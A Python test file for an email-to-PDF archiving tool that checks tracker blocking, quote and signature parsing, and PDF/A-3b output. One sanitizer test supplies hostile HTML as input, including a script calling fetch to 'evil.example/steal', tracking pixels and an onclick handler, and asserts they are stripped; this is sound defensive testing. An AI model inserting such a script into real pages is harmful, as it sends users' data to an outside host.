"""Tests for scripts.msgvault_pdf."""

from __future__ import annotations

import json
import subprocess
from email.message import EmailMessage
from pathlib import Path

from click.testing import CliRunner

from scripts import msgvault_pdf


def _build_sample_eml(
    *,
    subject: str = "Bestätigung Bestellung #42",
    html: str | None = None,
    text: str = "Hallo Enno,\n\nvielen Dank.\n\n> Vorherige Nachricht\n\n-- \nACME GmbH",
    include_cid_image: bool = False,
) -> bytes:
    msg = EmailMessage()
    msg["From"] = "ACME Service <service@acme.example>"
    msg["To"] = "Enno Richter <enno@nerdworks.de>"
    msg["Reply-To"] = "support@acme.example"
    msg["Date"] = "Sun, 20 Dec 2026 14:32:00 +0100"
    msg["Subject"] = subject
    msg["Message-ID"] = "<order-42@acme.example>"
    msg.set_content(text)
    if html:
        msg.add_alternative(html, subtype="html")
        if include_cid_image:
            # 2x2 red PNG
            png = (
                b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x02\x00\x00\x00\x02"
                b"\x08\x02\x00\x00\x00\xfd\xd4\x9as\x00\x00\x00\x14IDATx\x9cc\xf8\xcf"
                b"\xc0\xc0\xc0\xc0\xc4\xc0\x00\x00\x00\x00\xff\xff\x03\x00\x06\x06\x01"
                b"\xfe\x1f\xb2\xee\xb1\x00\x00\x00\x00IEND\xaeB`\x82"
            )
            html_part = msg.get_body(preferencelist=("html",))
            assert html_part is not None
            html_part.add_related(
                png, maintype="image", subtype="png", cid="<logo@acme.example>"
            )
    msg.add_attachment(
        b"%PDF-1.4\n", maintype="application", subtype="pdf", filename="Rechnung_42.pdf"
    )
    return msg.as_bytes()


def test_prepare_html_blocks_trackers_and_inlines_cid() -> None:
    raw_html = (
        "<html><head>"
        '<link rel="stylesheet" href="https://tracker.example/style.css">'
        '<style>@import url("https://tracker.example/font.css"); '
        '.bg { background-image: url("https://tracker.example/bg.png"); }</style>'
        "</head><body>"
        '<script>fetch("https://evil.example/steal")</script>'
        '<img src="https://tracker.example/open.gif" width="1" height="1">'
        '<img src="cid:logo@acme.example" alt="Logo">'
        '<p onclick="alert(1)">Hallo Welt</p>'
        "</body></html>"
    )
    doc, blocked = msgvault_pdf.prepare_html_document(
        raw_html, {"logo@acme.example": "data:image/png;base64,AAAA"}
    )
    assert blocked is True
    assert "tracker.example" not in doc
    assert "evil.example" not in doc
    assert "onclick" not in doc
    assert "<script" not in doc.lower()
    assert 'src="data:image/png;base64,AAAA"' in doc
    assert "Content-Security-Policy" in doc


def test_parse_plain_text_quotes_and_signature() -> None:
    blocks = msgvault_pdf.parse_plain_text(
        "Absatz 1.\n\n> Zitat 1\n>> Zitat 2\n\nAbsatz 2.\n-- \nSignaturzeile"
    )
    assert [b["type"] for b in blocks] == [
        "paragraph",
        "quote",
        "quote",
        "paragraph",
        "signature",
    ]
    assert blocks[1]["depth"] == 1
    assert blocks[2]["depth"] == 2
    assert "Signaturzeile" in blocks[4]["text"]


def test_eml_end_to_end_pdf_a3_with_chrome_and_embedded_eml(tmp_path: Path) -> None:
    html = (
        "<html><body>"
        "<h2>Bestellung #42</h2>"
        "<p>Sehr geehrter Herr Richter, anbei Ihre Bestätigung.</p>"
        '<img src="cid:logo@acme.example" width="24" height="24">'
        '<img src="https://tracker.invalid/pixel.gif" width="1" height="1">'
        "<table><tr><th>Artikel</th><th>Summe</th></tr><tr><td>Server</td><td>99,00 EUR</td></tr></table>"
        "</body></html>"
    )
    eml_path = tmp_path / "order42.eml"
    eml_path.write_bytes(_build_sample_eml(html=html, include_cid_image=True))
    out_pdf = tmp_path / "archive.pdf"

    runner = CliRunner()
    result = runner.invoke(
        msgvault_pdf.main,
        ["--eml", str(eml_path), "-o", str(out_pdf), "--json"],
    )
    assert result.exit_code == 0, result.output
    data = json.loads(result.output)
    assert Path(data["output"]) == out_pdf.resolve()
    assert data["pdf_standard"] == "a-3b"
    assert data["trackers_blocked"] is True
    assert data["embedded_files"] == ["order42.eml"]

    # Verify embedded .eml inside PDF/A-3b
    attached = subprocess.run(
        ["pdfdetach", "-list", str(out_pdf)], check=True, capture_output=True, text=True
    )
    assert "order42.eml" in attached.stdout

    # Verify full-text searchability (Typst header + invisible Chrome text layer + archival note)
    extracted = subprocess.run(
        ["pdftotext", str(out_pdf), "-"], check=True, capture_output=True, text=True
    ).stdout
    assert "Bestätigung Bestellung #42" in extracted
    assert "99,00 EUR" in extracted
    assert "order42.eml" in extracted
    assert "RFC-5322-Format" in extracted
    assert "Rechnung_42.pdf" in extracted


def test_eml_english_print_mode_plain_text(tmp_path: Path) -> None:
    eml_path = tmp_path / "plain.eml"
    eml_path.write_bytes(_build_sample_eml(subject="Contract Confirmation", html=None))
    out_pdf = tmp_path / "print.pdf"

    runner = CliRunner()
    result = runner.invoke(
        msgvault_pdf.main,
        [
            "--eml",
            str(eml_path),
            "-o",
            str(out_pdf),
            "--lang",
            "en",
            "--profile",
            "print",
            "--json",
        ],
    )
    assert result.exit_code == 0, result.output
    data = json.loads(result.output)
    assert data["embedded_files"] == []

    extracted = subprocess.run(
        ["pdftotext", str(out_pdf), "-"], check=True, capture_output=True, text=True
    ).stdout
    assert "Contract Confirmation" in extracted
    assert "From" in extracted
    assert "Page 1 / 1" in extracted
